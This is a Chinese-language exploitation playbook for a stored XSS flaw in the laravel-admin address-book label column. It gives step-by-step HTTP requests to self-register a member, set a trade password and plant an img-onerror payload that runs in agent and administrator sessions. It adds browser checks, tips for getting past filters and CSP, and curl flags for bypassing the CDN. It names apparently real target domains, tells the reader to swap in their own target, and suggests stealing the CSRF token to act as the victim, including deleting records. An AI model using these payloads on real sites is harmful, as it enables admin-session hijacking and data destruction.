# laravel-admin 地址簿 label 列存储型 XSS（低权限会员 → 代理/管理员后台会话）

## 0. 适用面与判据
适用：laravel-admin（z-song/laravel-admin）后台存在「普通用户写入、代理/管理员在 grid 列表查看」的字段，
且 grid 列直接输出、未走 `e()` / `{{ }}` / `htmlspecialchars`。

三处判据缺一不可：
1. **写入侧原样回显**：写接口响应里的字段值与提交的 HTML 完全一致（说明入库无编码/过滤）。
2. **后台侧原样落 DOM**：`GET /adminlink/user-addresses` 返回的 grid 中 `<td class="column-label">` 内出现
   原始 `<img src="x" onerror="...">`，**没有** `&lt;` / `&quot;` 实体化。
3. **浏览器真执行**：已登录后台的浏览器打开该页后，标志变量/DOM 节点可被读到。

阴性对照很重要：同批测过的 `/adminlink/user-bank-cards`（account_holder / bank_name 列）与
agent-settings 编辑表单回显**都被转义**，说明洞点集中在地址簿 label 列，而不是整站没编码。

## 1. 前置条件
- 一个低权限会员账号。若站点注册开放（POST /api/auth/register mode=account + 代理邀请码即可），
  无需审核、无需真实邮箱，自助注册后自动归属某代理。
- 该站写地址簿要求交易密码时，先用会员会话设置（POST /api/security/account action=trade_password）。
- 受害者侧：已登录 laravel-admin 的代理/管理员，且其 grid 会展示其名下用户的地址簿。
  （代理看名下用户，管理员看全量——所以受害面不是单个用户。）

## 2. 复现步骤（以实测站为例，域名/凭据替换成目标）
### 2.1 自助注册普通会员（如开放注册）
```
POST https://<HOST>/api/auth/register
Content-Type: application/json

{"mode":"account","username":"<NEW_USER>","password":"<REDACTED>",
 "password_confirmation":"<REDACTED>","invite_code":"<INVITE_CODE>"}
```
成功判据：200 且返回 `{"status":"success",...,"user":{"id":<N>,"pid":<代理ID>,...}}`；
随后在代理后台 `/adminlink/users` 列表中能看到该用户归属目标代理。
（若注册需要审核/邮箱，则改用任意已有低权限会员账号。）

### 2.2 设置交易密码（写入地址簿的前置）
```
POST https://<HOST>/api/security/account
Content-Type: application/json

{"action":"trade_password","current_password":"<REDACTED>",
 "password":"<REDACTED>","password_confirmation":"<REDACTED>"}
```
成功判据：`{"updated":true,"security":{"trade_password_set":true}}`。

### 2.3 写 payload 到 label
```
POST https://<HOST>/api/address-book
Content-Type: application/json
Authorization: Bearer <会员 token>

{"coin_id":"1","network":"TRON","address":"TXYZtestaddr",
 "label":"<b id=\"xqflag1\">xqflag1</b><img src=x onerror=\"window.__xqflag1=1\">",
 "trade_password":"<REDACTED>"}
```
成功判据：200 且 `data.address.label` **原样**包含 `<b ...><img ... onerror=...>`，
即后端没有做 HTML 编码（这是漏洞成立的第一个证据，也是最快的筛查点）。

> 想直接拿会话：把 payload 换成读 `document.querySelector('meta[name=csrf-token]').content`
> 再以受害者身份 POST 后台接口；生产测试建议只留标志变量，不写外带。

### 2.4 后台侧确认未转义
```
GET https://<HOST>/adminlink/user-addresses
Cookie: <代理/管理员 laravel-admin 会话>
```
在响应里搜刚写入的地址记录 id：
```html
<tr data-key="727">
  ...
  <td class="column-label"><b id="xqflag1">xqflag1</b><img src="x" onerror="window.__xqflag1=1"></td>
</tr>
```
出现原始尖括号 = 服务端输出未编码。

### 2.5 浏览器执行确认（判成立的最终证据）
Playwright / headless Chromium：
1. 登录 `https://<HOST>/adminlink/auth/login`（代理账号）；
2. `goto https://<HOST>/adminlink/user-addresses`；
3. `evaluate(() => window.__xqflag1)` → 期望 `1`；同时 `document.querySelectorAll('b#xqflag1').length == 1`。

## 3. 失败时的常见原因（按命中率排序）
1. **写接口就编码了**：回包 label 里尖括号变 `&lt;` → 服务端入库前做了 encode，换其它字段/其它用户可控文案（昵称、备注、工单、提现备注等）。
2. **后台列转义了**：grid HTML 里是 `&lt;img` → 该列用了 `e()`；对照同后台其它列找漏网的（本案例 bank-cards 是转义的，只有 address-book label 漏）。
3. **交易密码/风控挡住写入**：返回校验错误而不是 200；先完成 §2.2，或换不需要资金密码的写入点。
4. **payload 不触发**：`<script>` 在 innerHTML 场景不执行，用 `<img src=x onerror=...>`；注意页面若有 CSP，onerror 内联可能被拦，先看响应头 `Content-Security-Policy`。
5. **看错页面**：laravel-admin 有分页/筛选，确认 payload 那条在**当前页**；`data-key` 对得上才算看到了同一行。
6. **误判为整站 XSS**：必须做阴性对照（其它列转义），否则无法证明是单点输出编码缺陷。

## 4. 影响与后续利用
- 普通会员（可自助注册）→ 代理/管理员浏览器内任意 JS 执行，跨权限边界。
- laravel-admin 页面自带 `meta[name=csrf-token]`，payload 可直接读取后以受害者身份调用后台接口（含本任务同源的 `_handle_action_` 任意模型记录删除等）。
- 投递面：代理每天必看名下用户地址簿，访问即触发；不需要受害者点击第三方链接。

## 5. 复现环境备注（已脱敏）
- 前台 `https://web3-ceypto.com` ↔ 真实后台 `https://bodebn.cc/adminlink`。
- 直连时需 `curl --noproxy '*'`，必要时 `--resolve <host>:443:<源站IP>` 绕过 CDN 代理干扰。
- 浏览器验证用 playwright + chromium --no-sandbox；证据留存：写接口回包 JSON、后台 grid HTML 片段、evaluate 结果截图/日志。